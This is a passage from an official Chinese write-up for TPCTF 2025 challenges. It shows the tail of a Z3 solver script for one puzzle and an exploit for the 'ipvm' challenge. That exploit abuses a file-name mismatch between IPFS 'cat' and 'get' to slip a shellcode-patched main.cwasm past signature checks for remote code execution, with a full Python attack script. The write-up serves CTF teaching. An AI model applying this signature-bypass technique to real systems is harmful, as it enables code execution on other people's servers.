(self.tag)
 
def
 
simplify
(
self
):
 
return
 self
 
def
 
tags
(
self
):
 
yield
 self.tag
 
def
 
to_z3
(
self
):
 
assert
 cur_pc 
is
 
not
 
None
 
if
 self.tag 
in
 pc_order:
 
return
 BoolVal(
True
)
 
if
 self.tag.startswith(
"flag_bin_"
) 
or
 self.tag == 
"check_flag"
:
 
return
 Bool(self.tag)
 
for
 i 
in
 
reversed
(tag_pcs.get(self.tag, [])):
 
if
 i < cur_pc:
 
return
 format_z3(i, self.tag)
 
return
 BoolVal(
False
)
class
 
Neg
(
Query
):
 
def
 
__init__
(
self, query: Query
):
 self.query = query
 
def
 
__str__
(
self
):
 
return
 
f"-
{self.query}
"
 
def
 
__eq__
(
self, other
):
 
return
 
isinstance
(other, Neg) 
and
 self.query == other.query
 
def
 
__hash__
(
self
):
 
return
 
hash
(self.query)
 
def
 
simplify
(
self
):
 
if
 
isinstance
(self.query, Neg):
 
return
 self.query.query.simplify()
 
return
 ~self.query.simplify()
 
def
 
tags
(
self
):
 
return
 self.query.tags()
 
def
 
to_z3
(
self
):
 
return
 ~self.query.to_z3()
class
 
Group
(
Query
):
 
def
 
__init__
(
self, 
type
: 
str
, queries: 
list
[Query]
):
 self.
type
 = 
type
 self.queries = queries
 
def
 
__str__
(
self
):
 
assert
 self.queries
 sep = 
", "
 
if
 self.
type
 == 
"and"
 
else
 
" / "
 
return
 
f"(
{sep.join(
map
(
str
, self.queries))}
)"
 
def
 
unwrap
(
self, 
type
):
 
if
 self.
type
 == 
type
:
 result = []
 
for
 query 
in
 self.queries:
 result.extend(query.unwrap(
type
))
 
return
 result
 
return
 [self]
 
def
 
__eq__
(
self, other
):
 
return
 (
 
isinstance
(other, Group)
 
and
 self.
type
 == other.
type
 
and
 self.queries == other.queries
 )
 
def
 
__hash__
(
self
):
 
return
 
hash
((self.
type
, 
tuple
(self.queries)))
 
def
 
simplify
(
self
):
 negs = 
set
()
 queries = []
 
for
 query 
in
 self.queries:
 
for
 item 
in
 query.simplify().unwrap(self.
type
):
 
if
 
isinstance
(item, Group) 
and
 
not
 item.queries:
 
assert
 item.
type
 != self.
type
 
return
 item
 
if
 item 
in
 negs:
 
return
 Group(
"and"
 
if
 self.
type
 == 
"or"
 
else
 
"or"
, [])
 negs.add(~item)
 queries.append(item)
 
if
 
len
(queries) == 
1
:
 
return
 queries[
0
]
 
return
 Group(self.
type
, queries)
 
def
 
tags
(
self
):
 
for
 query 
in
 self.queries:
 
yield
 
from
 query.tags()
 
def
 
to_z3
(
self
):
 queries = [query.to_z3() 
for
 query 
in
 self.queries]
 
return
 And(queries) 
if
 self.
type
 == 
"and"
 
else
 Or(queries)
def
 
take_atom
(
lexer
):
 token = 
next
(lexer)
 
if
 token == Token(
"("
):
 
return
 take_expr(lexer)
 
elif
 token == Token(
"-"
):
 
return
 ~take_atom(lexer)
 
elif
 
isinstance
(token, 
str
):
 
return
 Tag(token)
 
else
:
 
raise
 ValueError(
f"Unexpected 
{token}
"
)
def
 
take_expr
(
lexer
):
 stack = [take_atom(lexer)]
 
while
 
True
:
 
try
:
 token = 
next
(lexer)
 
except
 StopIteration:
 
break
 
if
 token == Token(
"/"
):
 value = take_atom(lexer)
 stack[-
1
] = stack[-
1
] | value
 
elif
 token == Token(
","
):
 stack.append(take_atom(lexer))
 
elif
 token == Token(
")"
):
 
break
 
else
:
 
raise
 ValueError(
f"Unexpected 
{token}
"
)
 
return
 Group(
"and"
, stack)
def
 
parse_query
(
query: 
str
):
 lexer = Lexer(query)
 
return
 take_expr(lexer)
class
 
Implication
:
 
def
 
__init__
(
self, condition, consequence: 
list
[
str
]
):
 self.condition = condition
 self.consequence = consequence
 
def
 
__str__
(
self
):
 cond = 
str
(self.condition)
 
if
 cond.startswith(
"("
):
 cond = cond[
1
:-
1
]
 cons = 
", "
.join(
map
(
str
, self.consequence))
 
return
 
f"
{cond}
 -> 
{cons}
"
def
 
parse_implication
(
implication: 
str
) -> Implication:
 lhs, rhs = implication.split(
"->"
)
 
return
 Implication(parse_query(lhs), parse_query(rhs).unwrap(
"and"
))
with
 
open
(
"implications_new.txt"
) 
as
 f:
 imps = []
 
for
 i, line 
in
 
enumerate
(f):
 line = line.strip()
 
if
 
not
 line:
 
continue
 imps.append(parse_implication(line))
for
 imp 
in
 tqdm(imps):
 imp.condition = imp.condition.simplify()
who_implies = {}
who_implies_neg = {}
for
 i, imp 
in
 
enumerate
(imps):
 
for
 tag 
in
 imp.consequence:
 
if
 
isinstance
(tag, Tag):
 who_implies.setdefault(tag.tag, []).append(i)
 
elif
 
isinstance
(tag, Neg):
 who_implies_neg.setdefault(tag.query.tag, []).append(i)
pcs = [
"check_flag"
]
while
 
True
:
 pc = pcs[-
1
]
 
if
 pc 
not
 
in
 who_implies_neg:
 
break
 
assert
 
len
(who_implies_neg[pc]) == 
1
 imp = imps[who_implies_neg[pc][
0
]]
 
assert
 
len
(imp.consequence) == 
2
 other = (
 imp.consequence[
0
]
 
if
 
isinstance
(imp.consequence[
1
], Neg)
 
else
 imp.consequence[
0
]
 )
 
assert
 
isinstance
(other, Tag)
 pcs.append(other.tag)
print
(
len
(pcs))
pc_order = {pc: i 
for
 i, pc 
in
 
enumerate
(pcs)}
important_imps = []
tag_pcs = {}
for
 imp 
in
 tqdm(imps):
 
if
 
isinstance
(imp.condition, Tag) 
and
 imp.condition.tag 
in
 pcs:
 
continue
 
assert
 
len
(imp.consequence) == 
1
 tag = imp.consequence[
0
]
 
if
 
isinstance
(tag, Neg):
 
continue
 tag = tag.tag
 
if
 tag == 
"hooray"
:
 
continue
 pc = 
None
 
for
 t 
in
 imp.condition.tags():
 
if
 t 
in
 pc_order:
 
assert
 pc 
is
 
None
 pc = t
 
assert
 pc
 pc = pc_order[pc]
 imp.pc = pc
 important_imps.append(imp)
 tag_pcs.setdefault(tag, []).append(pc)
for
 pcs 
in
 tag_pcs.values():
 pcs.sort()
defs = {}
solver = Solver()
for
 imp 
in
 tqdm(important_imps):
 tag = imp.consequence[
0
].tag
 pc = imp.pc
 cur_pc = pc
 key = (pc, tag)
 val = defs.setdefault(key, BoolVal(
False
))
 defs[key] = val | imp.condition.to_z3()
for
 (pc, tag), val 
in
 defs.items():
 solver.add(format_z3(pc, tag) == val)
pcs = tag_pcs[
"flag_correct"
]
assert
 
len
(pcs) == 
1
solver.add(format_z3(pcs[
0
], 
"flag_correct"
))
assert
 solver.check() == sat
model = solver.model()
ors = []
bits = []
flags = 
set
()
for
 i 
in
 
range
(
256
):
 fl = 
f"flag_bin_
{i:02x}
"
 bits.append(
"01"
[
int
(is_true(model[Bool(fl)]))])
 ors.append(Bool(fl) != is_true(model[Bool(fl)]))
 
if
 is_true(model[Bool(fl)]):
 flags.add(fl)
solver.add(Or(*ors))
assert
 solver.check() == unsat
print
(flags)
chs = []
for
 i 
in
 
range
(
32
):
 bs = bits[i * 
8
 : (i + 
1
) * 
8
]
 chs.append(
chr
(
int
(
""
.join(
reversed
(bs)), 
2
)))
print
(
""
.join(chs))
```

代码看着很长，但大部分是重复的表达式解析部分。完整跑完一次 exp 大概需要一分钟，还在可以接受的范围内吧。

猜猜是谁写 exp 比出题时间长。

## ipvm

这个题基于 IPFS ，一种去中心化的文件存储协议。IPFS 本质上是把一份数据拆成很多块，每一块按哈希值唯一标识，最后这份数据也会由哈希值标识（其所有子块的哈希值拼接再哈希，见 Merkle Tree），称为 CID；之后这些块会被分发到 P2P 网络上。理想情况下，你只需要有一份数据或文件的 CID，就可以从网络上递归下载到这个文件的所有子块。听上去很酷！但实际上 P2P 在现实中远没有想象中那么好用；此外 IPFS 也有多种设计上的缺陷，详见 How IPFS is broken ——虽然这么说，现在 IPFS 似乎还颇有些人在用，仁者见仁智者见智吧。

回到题目上来。题目基于 IPFS 做了一个神秘的 wasm 运行平台。通过 CID 上传文件，你可以：

build ：上传一个含 wat / wasm 的文件夹（是的，IPFS 支持文件夹），服务器将其优化编译后 签名 并返回编译后的 package CID

run ：上传一个 package CID，服务器验证签名后运行

对，似乎就这么简单。这能有什么漏洞吗？

我们知道，wasm 的运行过程一般是先 AOT 编译再本地运行。这里 build 和 run 是把这个过程拆开了，这里就可能会 RCE，因为 build 出来的东西完全就是本地代码，如果我们能控制 run 的输入，就可以为所欲为了。不过这个签名很烦人。如果不是正常 build 出来的东西，是没法过签名验证的。wasmtime 这个运行环境以安全著称，我们很难从 wasm 出发去干出一些 0day RCE。怎么办呢？

如果你观察足够细致的话，会发现题目在读取文件夹中文件时有一些不一致的地方。第一种是 ipfs_read ，这个函数会直接调用 ipfs cat <path> 来打印文件内容。这里的 path ，既可以是 CID 本身（当然这要求 CID 对应文件而非文件夹），也可以是 CID 的子文件路径（例如 CID/config.json ）；第二种是，新建一个临时文件夹，然后用 ipfs get <CID> 将 CID 中的所有文件下载到这个临时文件夹中。

分别使用这两种方法，看似是无意之举，实际上是有意为之。我们调查后不难发现，IPFS 记录文件夹块使用的是 DAG-PB 格式。其 protobuf 如下：

| 1 2 3 4 5 6 7 8 9 10 11 12 13 14 15 16 17 18 |

```
1
2
3
4
5
6
7
8
9
10
11
12
13
14
15
16
17
18
```

| message PBLink { // binary CID (with no multibase prefix) of the target object optional bytes Hash = 1; // UTF-8 string name optional string Name = 2; // cumulative size of target object optional uint64 Tsize = 3; } message PBNode { // refs to other objects repeated PBLink Links = 2; // opaque user data optional bytes Data = 1; } |

```
message PBLink {
 // binary CID (with no multibase prefix) of the target object
 optional bytes Hash = 1;
 // UTF-8 string name
 optional string Name = 2;
 // cumulative size of target object
 optional uint64 Tsize = 3;
}
message PBNode {
 // refs to other objects
 repeated PBLink Links = 2;
 // opaque user data
 optional bytes Data = 1;
}
```

看到这里我们不难萌生一个邪恶的想法，如果一个 PBNode 中有多个名字相同的 PBLink （对应文件夹中多个同名文件）会发生什么？稍加测试便会发现， ipfs cat 会返回第一个文件的内容，而 ipfs get 会依次写入所有文件，自然导致文件是最后一个文件的内容。有了这里的不一致性，我们便可以向 build 出的 package 中恶意追加一个 main.cwasm ，在签名验证时由于使用 ipfs cat 会正常通过，而在 ipfs get 下载并执行时就会执行我们恶意的 main.cwasm 。这样就可以实现 RCE 了。

关于 main.cwasm 的构造，我是直接用 IDA patch 了一个编译好的 main.cwasm ，往函数执行部分塞了段 shellcode。

注：使用 protoc dag.proto --python_out . 编译 protobuf

注：使用 protoc dag.proto --python_out . 编译 protobuf

exp.cwasm

| 1 2 3 4 5 6 7 8 9 10 11 12 13 14 15 16 17 18 19 20 |

```
1
2
3
4
5
6
7
8
9
10
11
12
13
14
15
16
17
18
19
20
```

| syntax = "proto3" ; message PBLink { // binary CID (with no multibase prefix) of the target object optional bytes Hash = 1 ; // UTF-8 string name optional string Name = 2 ; // cumulative size of target object optional uint64 Tsize = 3 ; } message PBNode { // refs to other objects repeated PBLink Links = 2 ; // opaque user data optional bytes Data = 1 ; } |

```
syntax = 
"proto3"
;
message 
PBLink
 {
 
// binary CID (with no multibase prefix) of the target object
 
optional
 
bytes
 Hash = 
1
;
 
// UTF-8 string name
 
optional
 
string
 Name = 
2
;
 
// cumulative size of target object
 
optional
 
uint64
 Tsize = 
3
;
}
message 
PBNode
 {
 
// refs to other objects
 
repeated
 PBLink Links = 
2
;
 
// opaque user data
 
optional
 
bytes
 Data = 
1
;
}
```

| 1 2 3 4 |

```
1
2
3
4
```

| { "name" : "test" , "entrypoint" : "add" } |

```
{
 
"name"
:
 
"test"
,
 
"entrypoint"
:
 
"add"
}
```

| 1 2 3 4 5 |

```
1
2
3
4
5
```

| ( module ( func $add ( export "add" ) ( param $a i32 ) ( param $b i32 ) ( result i32 ) ( i32.add ( local.get $a ) ( local.get $b )) ) ) |

```
(
module
 
(
func
 
$add
 
(
export
 
"add"
)
 
(
param
 
$a
 
i32
)
 
(
param
 
$b
 
i32
)
 
(
result
 
i32
)
 
(
i32.add
 
(
local.get
 
$a
)
 
(
local.get
 
$b
))
 
)
)
```

| 1 2 3 4 5 6 7 8 9 10 11 12 13 14 15 16 17 18 19 20 21 22 23 24 25 26 27 28 29 30 31 32 33 |

```
1
2
3
4
5
6
7
8
9
10
11
12
13
14
15
16
17
18
19
20
21
22
23
24
25
26
27
28
29
30
31
32
33
```

| from dag_pb2 import * from base58 import b58decode import subprocess as sp import requests as rq ip, port = '127.0.0.1 8000' .split() base = f"http:// {ip} : {port} " ipfs = [ "ipfs" , "--api" , f"/ip4/ {ip} /tcp/ {port} " ] def add ( path ): output = sp.check_output(ipfs + [ "add" , "-r" , path]).decode().strip() line = output.splitlines()[- 1 ] return line.split()[ 1 ] built = rq.post( f" {base} /build" , json={ "cid" : add( "build" )}).json() output = sp.check_output(ipfs + [ "block" , "get" , built[ "cid" ]]) node = PBNode() node.ParseFromString(output) exp = add( "exp.cwasm" ) node.Links.insert( 2 , PBLink(Hash=b58decode(exp), Name= "main.cwasm" , Tsize= 13483 )) p = sp.Popen(ipfs + [ "block" , "put" , "--format=v0" ], stdin=sp.PIPE, stdout=sp.PIPE) p.stdin.write(node.SerializeToString()) p.stdin.close() modified = p.stdout.read().decode().strip() output = rq.post( f" {base} /run" , json={ "cid" : modified, "args" : "1" }).json() print (output) |

```
from
 dag_pb2 
import
 *
from
 base58 
import
 b58decode
import
 subprocess 
as
 sp
import
 requests 
as
 rq
ip, port = 
'127.0.0.1 8000'
.split()
base = 
f"http://
{ip}
:
{port}
"
ipfs = [
"ipfs"
, 
"--api"
, 
f"/ip4/
{ip}
/tcp/
{port}
"
]
def
 
add
(
path
):
 output = sp.check_output(ipfs + [
"add"
, 
"-r"
, path]).decode().strip()
 line = output.splitlines()[-
1
]
 
return
 line.split()[
1
]
built = rq.post(
f"
{base}
/build"
, json={
"cid"
: add(
"build"
)}).json()
output = sp.check_output(ipfs + [
"block"
, 
"get"
, built[
"cid"
]])
node = PBNode()
node.ParseFromString(output)
exp = add(
"exp.cwasm"
)
node.Links.insert(
2
, PBLink(Hash=b58decode(exp), Name=
"main.cwasm"
, Tsize=
13483
))
p = sp.Popen(ipfs + [
"block"
, 
"put"
, 
"--format=v0"
], stdin=sp.PIPE, stdout=sp.PIPE)
p.stdin.write(node.SerializeToString())
p.stdin.close()
modified = p.stdout.read().decode().strip()
output = rq.post(
f"
{base}
/run"
, json={
"cid"
: modified, 
"args"
: 
"1"
}).json()
print
(output)
```

题后注：实际上这题的漏洞并不复杂，题目中包含的 wat2wasm 完全是干扰项（ 出题人怕题目的漏洞点太一眼了 ），不过似乎干扰效果过头了（被打）。

[Writeup] TPCTF 2025 官方部分题解

https://mivik.moe/2025/solution/tpctf-2025/

Mivik

2025-03-09

2026-03-26
